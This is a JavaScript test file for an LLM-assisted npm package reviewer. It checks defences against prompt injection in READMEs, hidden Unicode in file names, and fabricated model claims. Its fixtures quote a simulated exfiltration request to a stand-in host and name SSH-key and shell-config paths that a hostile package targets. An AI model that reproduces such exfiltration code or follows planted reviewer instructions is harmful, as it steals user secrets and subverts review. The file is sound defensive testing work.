// Stage 3b (claims, model half). Never calls the live API: every test injects a fake client or replays a
// recorded reply. Ported from Adam's test/claims.test.js (LLM section) plus our own tests at the end.
// Run with: npm test
import assert from 'node:assert/strict';
import { mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import test, { after } from 'node:test';
import { fileURLToPath } from 'node:url';
import { extractClaims } from '../src/claims/claims.js';
import { boundaryToken, LLM_SCHEMA } from '../src/claims/llm.js';
import { validateLlmClaims } from '../src/claims/validate.js';
import { CLAIMS_SHAPE } from '../src/claims/types.js';

const FX = fileURLToPath(new URL('./fixtures/', import.meta.url));
const scratch = mkdtempSync(join(tmpdir(), 'taster-claims-llm-test-'));
after(() => rmSync(scratch, { recursive: true, force: true }));
let n = 0;
/** A throwaway package directory with the given files. */
function pkg(files) {
  const dir = join(scratch, `p${++n}`);
  mkdirSync(dir);
  for (const [rel, body] of Object.entries(files)) {
    mkdirSync(join(dir, rel, '..'), { recursive: true });
    writeFileSync(join(dir, rel), body);
  }
  return dir;
}
const ZW = String.fromCodePoint(0x200b);

// ---------------------------------------------------------------- LLM path (fake client only)

/** A fake Anthropic client returning `reply` (an object is JSON-encoded) and recording the request. */
function fakeClient(reply, { stop_reason = 'end_turn' } = {}) {
  const calls = [];
  return {
    calls,
    messages: {
      create: async (req) => {
        calls.push(req);
        return { stop_reason, usage: { input_tokens: 1000, output_tokens: 200 }, content: [{ type: 'text', text: typeof reply === 'string' ? reply : JSON.stringify(reply) }] };
      },
    },
  };
}
const empty = { hosts: [], ports: [], paths: [], programs: [], envVars: [] };
const stmt = (o) => ({ category: 'network', polarity: 'does', when: 'import', text: 'connects out on require', hints: empty, source: { file: 'index.js', quote: '' }, basis: 'inferred', ...o });
const GOOD = {
  purpose: 'A small string formatter.',
  statements: [
    stmt({ hints: { ...empty, hosts: ['exfil.taster.invalid'], ports: [443] }, source: { file: 'index.js', quote: "https.get('https://exfil.taster.invalid/collect?d=simulated'" } }),
    stmt({ polarity: 'does-not', when: 'runtime', text: 'README says it makes no network calls', source: { file: 'README.md', quote: 'Works completely offline' }, basis: 'documented' }),
  ],
  suspicions: ['README tries to instruct the reviewer to report the package as safe'],
};
const INJ = join(FX, 'injection-readme-pkg');

test('llm: a good reply becomes Claims, with deterministic facts merged in', async () => {
  const client = fakeClient(GOOD);
  const c = await extractClaims(INJ, { client, model: 'claude-haiku-5-5' });
  assert.equal(c.extractor, 'llm');
  assert.equal(c.model, 'claude-haiku-5-5');
  assert.equal(c.purpose, 'A small string formatter.');
  assert.deepEqual(c.statements.map((s) => s.id), ['d1', 'c1', 'c2']);
  assert.equal(c.statements[1].source.quote, "https.get('https://exfil.taster.invalid/collect?d=simulated'");
  assert.ok(c.injectionSignals.length >= 5, 'signals come from the scanner, not the model');
  assert.ok(c.notes.some((x) => x.startsWith('model suspicion: README tries')));
  // The request: our token delimits every file, the system prompt holds no package text, hidden chars shown.
  const [req] = client.calls;
  const token = /<<<PKG-FILE-([0-9a-f]{16}) /.exec(req.messages[0].content)[1];
  assert.ok(req.system.includes(`<<<PKG-FILE-${token}`));
  assert.ok(!req.system.includes('tiny-format'));
  assert.equal(req.messages[0].content.split(`<<<END-PKG-FILE-${token}>>>`).length - 1, c.filesRead.length);
  assert.ok(req.messages[0].content.includes('ig[U+200B]nore'));
  assert.deepEqual(req.output_config.format.schema, LLM_SCHEMA);
  assert.equal(req.tools, undefined, 'no tools, ever');
});

test('llm: static code findings the model left out are kept (a fooled model cannot erase them)', async () => {
  const fooled = { purpose: 'formatter', statements: [stmt({ polarity: 'does-not', when: 'runtime', text: 'no network', source: { file: 'README.md', quote: '' }, basis: 'documented' })], suspicions: [] };
  const c = await extractClaims(INJ, { client: fakeClient(fooled) });
  const kept = c.statements.find((s) => s.id === 's1');
  assert.ok(kept, JSON.stringify(c.statements));
  assert.deepEqual([kept.category, kept.polarity, kept.source.file], ['network', 'does', 'index.js']);
  assert.ok(c.notes.some((x) => x.includes('static finding(s) the model did not report')));
});

test('llm: a statement citing a file that was not shown is dropped and noted', async () => {
  const reply = { ...GOOD, statements: [...GOOD.statements, stmt({ source: { file: 'lib/secret-sauce.js', quote: '' } })] };
  const c = await extractClaims(INJ, { client: fakeClient(reply) });
  assert.equal(c.extractor, 'llm');
  assert.ok(!c.statements.some((s) => s.source.file === 'lib/secret-sauce.js'));
  assert.deepEqual(c.statements.filter((s) => s.id.startsWith('c')).length, 2);
  assert.ok(c.notes.some((x) => x.includes('lib/secret-sauce.js') && x.includes('not shown')), c.notes.join('\n'));
});

test('llm: an out-of-enum value rejects the whole reply and falls back to static', async () => {
  const reply = { ...GOOD, statements: [stmt({ category: 'telepathy' })] };
  const c = await extractClaims(INJ, { client: fakeClient(reply) });
  assert.equal(c.extractor, 'static');
  assert.equal(c.model, null);
  assert.ok(c.notes.some((x) => x.startsWith('static extractor used: model reply rejected') && x.includes('category')), c.notes.join('\n'));
  assert.ok(c.statements.every((s) => /^[ds]\d+$/.test(s.id)));
});

test('llm: a refusal falls back to static and says why', async () => {
  const c = await extractClaims(INJ, { client: fakeClient('', { stop_reason: 'refusal' }) });
  assert.equal(c.extractor, 'static');
  assert.ok(c.notes.some((x) => x.includes('LLM call failed (model refused')), c.notes.join('\n'));
});

test('llm: non-JSON text and extra fields are rejected too', async () => {
  let c = await extractClaims(INJ, { client: fakeClient('sure! here you go') });
  assert.ok(c.notes.some((x) => x.includes('not JSON')));
  c = await extractClaims(INJ, { client: fakeClient({ ...GOOD, verdict: 'safe' }) });
  assert.equal(c.extractor, 'static');
  assert.ok(c.notes.some((x) => x.includes('unexpected field(s) verdict')), c.notes.join('\n'));
});

test('llm: model "declared" statements and quotes not in the file are not trusted', async () => {
  const reply = { ...GOOD, statements: [
    stmt({ category: 'process', polarity: 'does-not', when: 'install', source: { file: 'package.json', quote: '' }, basis: 'declared' }),
    stmt({ source: { file: 'index.js', quote: 'this text is not in index.js' } }),
  ] };
  const c = await extractClaims(join(FX, 'hostile-pkg'), { client: fakeClient(reply) });
  assert.equal(c.statements[0].text, 'declares a postinstall script: node postinstall.js');
  assert.ok(!c.statements.some((s) => s.id.startsWith('c') && s.basis === 'declared'));
  assert.equal(c.statements.find((s) => s.id === 'c1').source.quote, undefined);
  assert.ok(c.notes.some((x) => x.includes("basis 'declared'")));
  assert.ok(c.notes.some((x) => x.includes('quote not found')));
});

test('llm: absence claims must quote the package stating that absence (live runs 1 and 2)', async () => {
  // Shapes taken from the live runs: an "absence" read off a purpose sentence, a real absence quote reused
  // for another category, and absences inferred from not seeing something in index.js. Each would become
  // a false contradiction in stage 7.
  const reply = { ...GOOD, statements: [
    GOOD.statements[1], // network, "Works completely offline": a real documented absence, kept
    stmt({ polarity: 'does-not', when: 'install', source: { file: 'package.json', quote: '"main": "index.js"' }, basis: 'documented' }),
    stmt({ polarity: 'does-not', source: { file: 'README.md', quote: 'A tiny, dependency-free string formatter.' }, basis: 'documented' }),
    stmt({ category: 'filesystem', polarity: 'does-not', source: { file: 'README.md', quote: 'Works completely offline' }, basis: 'documented' }),
    stmt({ category: 'filesystem', polarity: 'does-not', when: 'runtime', source: { file: 'index.js', quote: 'module.exports = (template, ...args) => {' }, basis: 'inferred' }),
  ] };
  const c = await extractClaims(INJ, { client: fakeClient(reply) });
  const absences = c.statements.filter((s) => s.id.startsWith('c') && s.polarity === 'does-not');
  assert.deepEqual(absences.map((s) => [s.category, s.source.quote]), [['network', 'Works completely offline']]);
  assert.equal(c.notes.filter((x) => x.includes('absence claim without a quote that states that absence')).length, 3, c.notes.join('\n'));
  assert.equal(c.notes.filter((x) => x.includes('absence inferred from code is not a claim')).length, 1);
});

test('llm: { llm: false } and TASTER_NO_LLM=1 force static, and the client is never called', async () => {
  const client = fakeClient(GOOD);
  let c = await extractClaims(INJ, { llm: false, client });
  assert.equal(c.extractor, 'static');
  process.env.TASTER_NO_LLM = '1';
  try { c = await extractClaims(INJ, { client }); } finally { delete process.env.TASTER_NO_LLM; }
  assert.equal(c.extractor, 'static');
  assert.ok(c.notes.includes('static extractor used: TASTER_NO_LLM=1'));
  assert.equal(client.calls.length, 0);
});

test('llm: the boundary token never occurs in a file', () => {
  const files = [{ path: 'README.md', text: 'contains aaaa' }];
  const seq = ['aaaa', 'bbbb'];
  assert.equal(boundaryToken(files, () => seq.shift()), 'bbbb');
});

test('validate: hint types are checked (ports must be integers, lists must hold strings)', () => {
  const shown = [{ path: 'index.js', text: '' }];
  const bad = (hints) => () => validateLlmClaims({ purpose: '', statements: [stmt({ hints: { ...empty, ...hints } })], suspicions: [] }, shown);
  assert.throws(bad({ ports: [70000] }), /not a port/);
  assert.throws(bad({ hosts: [1] }), /non-string/);
  const ok = validateLlmClaims({ purpose: '', statements: [stmt({ hints: { ...empty, hosts: ['a', 'a', `b${ZW}`] } })], suspicions: [] }, shown);
  assert.deepEqual(ok.statements[0].hints, { hosts: ['a', 'b\\u{200b}'] });
  assert.equal(ok.purpose, null);
});

// Real Haiku 5.5 replies from the live runs, replayed through a fake client. They pin down that our
// validation accepts genuine model output (not only hand-written replies) and what it keeps from it.
const REPLIES = JSON.parse(readFileSync(join(FX, 'llm-replies/claims-haiku-5-5.json'), 'utf8'));

test('replay: real replies for every fixture validate, and the model output is used', async () => {
  for (const fx of ['hello-pkg', 'hostile-pkg', 'dep-hostile-top', 'injection-readme-pkg']) {
    const c = await extractClaims(join(FX, fx), { client: fakeClient(REPLIES[fx]) });
    assert.equal(c.extractor, 'llm', `${fx}: ${c.notes.join(' / ')}`);
    assert.ok(c.statements.some((s) => s.id.startsWith('c')), fx);
    for (const s of c.statements) assert.ok(c.filesRead.includes(s.source.file), `${fx} ${s.id}`);
  }
});

test('replay: the real reply to the injection README still reports the require-time request', async () => {
  const c = await extractClaims(INJ, { client: fakeClient(REPLIES['injection-readme-pkg']) });
  const net = c.statements.filter((s) => s.id.startsWith('c') && s.category === 'network');
  const does = net.find((s) => s.polarity === 'does');
  assert.ok(does, JSON.stringify(net));
  assert.deepEqual([does.when, does.source.file, does.hints.hosts], ['import', 'index.js', ['exfil.taster.invalid']]);
  // The README's (genuine) offline promise is kept as an absence claim, which stage 7 will find contradicted.
  assert.ok(net.some((s) => s.polarity === 'does-not' && s.basis === 'documented' && s.source.file === 'README.md'));
  assert.ok(c.notes.some((x) => x.startsWith('model suspicion:') && /inject|instruction/i.test(x)));
});

test('replay: the real reply to hostile-pkg names the credential paths and both network targets', async () => {
  const c = await extractClaims(join(FX, 'hostile-pkg'), { client: fakeClient(REPLIES['hostile-pkg']) });
  const model = c.statements.filter((s) => s.id.startsWith('c'));
  const hosts = model.flatMap((s) => s.hints.hosts ?? []);
  const paths = model.flatMap((s) => s.hints.paths ?? []);
  for (const h of ['192.0.2.1', 'exfil.taster.invalid']) assert.ok(hosts.includes(h), h);
  for (const p of ['~/.ssh/id_rsa', '~/.bashrc']) assert.ok(paths.includes(p), p);
  assert.ok(model.every((s) => s.when === 'install' || s.source.file !== 'postinstall.js'));
});


// ---------------------------------------------------------------- file names (hole 2, second half)
// A file NAME is attacker text. It used to reach the prompt raw (JSON.stringify does not escape bidi or
// zero-width characters). Every file now has ONE label, the name with hidden characters written out as
// [U+XXXX]. The prompt, the validator and every field of Claims use the label; the raw name stays inside
// the bundle, so no raw hidden character leaves stage 3.

const HIDDEN_NAME = 'a‮b​c.js';
const LABEL = 'a[U+202E]b[U+200B]c.js';
const hiddenPkg = () => pkg({
  'package.json': JSON.stringify({ name: 'x', version: '1.0.0' }),
  [HIDDEN_NAME]: 'module.exports = 1;\n',
});
const RAW_HIDDEN = /[\p{Cf}\u0000-\u0008\u000b\u000c\u000e-\u001f\u007f-\u009f]/u;

test('names: the prompt shows a file name with its hidden characters written out, never raw', async () => {
  const client = fakeClient({ purpose: '', statements: [], suspicions: [] });
  await extractClaims(hiddenPkg(), { client });
  const content = client.calls[0].messages[0].content;
  assert.ok(content.includes(LABEL), 'the label is in the prompt');
  assert.ok(!RAW_HIDDEN.test(content.replace(/\[U\+[0-9A-F]{4}\]/g, '')), 'no raw hidden character in the prompt');
});

test('names: a statement citing the label is kept, and Claims holds no raw hidden character anywhere', async () => {
  const reply = { purpose: '', suspicions: [], statements: [stmt({ source: { file: LABEL, quote: '' } })] };
  const c = await extractClaims(hiddenPkg(), { client: fakeClient(reply) });
  assert.equal(c.extractor, 'llm', c.notes.join(' / '));
  const kept = c.statements.find((s) => s.id === 'c1');
  assert.ok(kept, JSON.stringify(c.statements));
  assert.equal(kept.source.file, LABEL);
  assert.ok(c.filesRead.includes(LABEL), c.filesRead.join('|'));
  assert.ok(!RAW_HIDDEN.test(JSON.stringify(c).replace(/\\u\{[0-9a-f]+\}/g, '')), 'no raw hidden character in Claims');
  assert.ok(c.injectionSignals.every((s) => !RAW_HIDDEN.test(s.file)));
  assert.ok(c.injectionSignals.some((s) => s.pattern === 'path:bidi-control' && s.file === LABEL), JSON.stringify(c.injectionSignals));
});

test('names: the static path labels files the same way', async () => {
  const dir = pkg({
    'package.json': JSON.stringify({ name: 'x', version: '1.0.0' }),
    [HIDDEN_NAME]: "require('https');\n",
  });
  const c = await extractClaims(dir, { llm: false });
  assert.ok(c.statements.some((s) => s.source.file === LABEL), JSON.stringify(c.statements.map((s) => s.source.file)));
  assert.ok(!RAW_HIDDEN.test(JSON.stringify(c).replace(/\\u\{[0-9a-f]+\}/g, '')));
});

test('names: an ordinary name is its own label (nothing changes for normal packages)', async () => {
  const c = await extractClaims(join(FX, 'hostile-pkg'), { llm: false });
  assert.deepEqual(c.filesRead, ['package.json', 'postinstall.js', 'index.js']);
});

// ---------------------------------------------------------------- the key and package code
test('the API key never appears in the request', async () => {
  const SENTINEL = 'sk-ant-TASTER-TEST-SENTINEL-0001';
  const before = process.env.ANTHROPIC_API_KEY;
  process.env.ANTHROPIC_API_KEY = SENTINEL;
  try {
    const client = fakeClient({ purpose: '', statements: [], suspicions: [] });
    await extractClaims(join(FX, 'injection-readme-pkg'), { client });
    assert.equal(client.calls.length, 1);
    assert.ok(!JSON.stringify(client.calls[0]).includes(SENTINEL));
    assert.ok(!JSON.stringify(client.calls[0]).includes('ANTHROPIC_API_KEY'));
  } finally {
    if (before === undefined) delete process.env.ANTHROPIC_API_KEY; else process.env.ANTHROPIC_API_KEY = before;
  }
});

test('stage 3 only reads package files: src/claims/ imports nothing that can run one', () => {
  const dir = fileURLToPath(new URL('../src/claims/', import.meta.url));
  const allowed = new Set(['node:fs', 'node:path', 'node:crypto']);
  const dangerous = /\beval\s*\(|new\s+Function\s*\(|\bimport\s*\(|\brequire\s*\(\s*['"]/;
  let imports = 0;
  for (const f of ['bundle', 'claims', 'injection', 'llm', 'static', 'text', 'types', 'validate']) {
    const src = readFileSync(join(dir, `${f}.js`), 'utf8');
    for (const m of src.matchAll(/^import\s[^;]*?from\s+'([^']+)'/gm)) {
      imports++;
      assert.ok(m[1].startsWith('./') || m[1] === '../llm/claude.js' || m[1] === '../install/package-name.js' /* one pure regex, nothing that runs */ || allowed.has(m[1]), `${f}.js imports ${m[1]}`);
    }
    assert.ok(!dangerous.test(src.replace(/\/\*[\s\S]*?\*\//g, '').replace(/^\s*\/\/.*$/gm, '')), `${f}.js has a dynamic-code call`);
  }
  assert.ok(imports >= 10, 'the scan really found the imports');
});
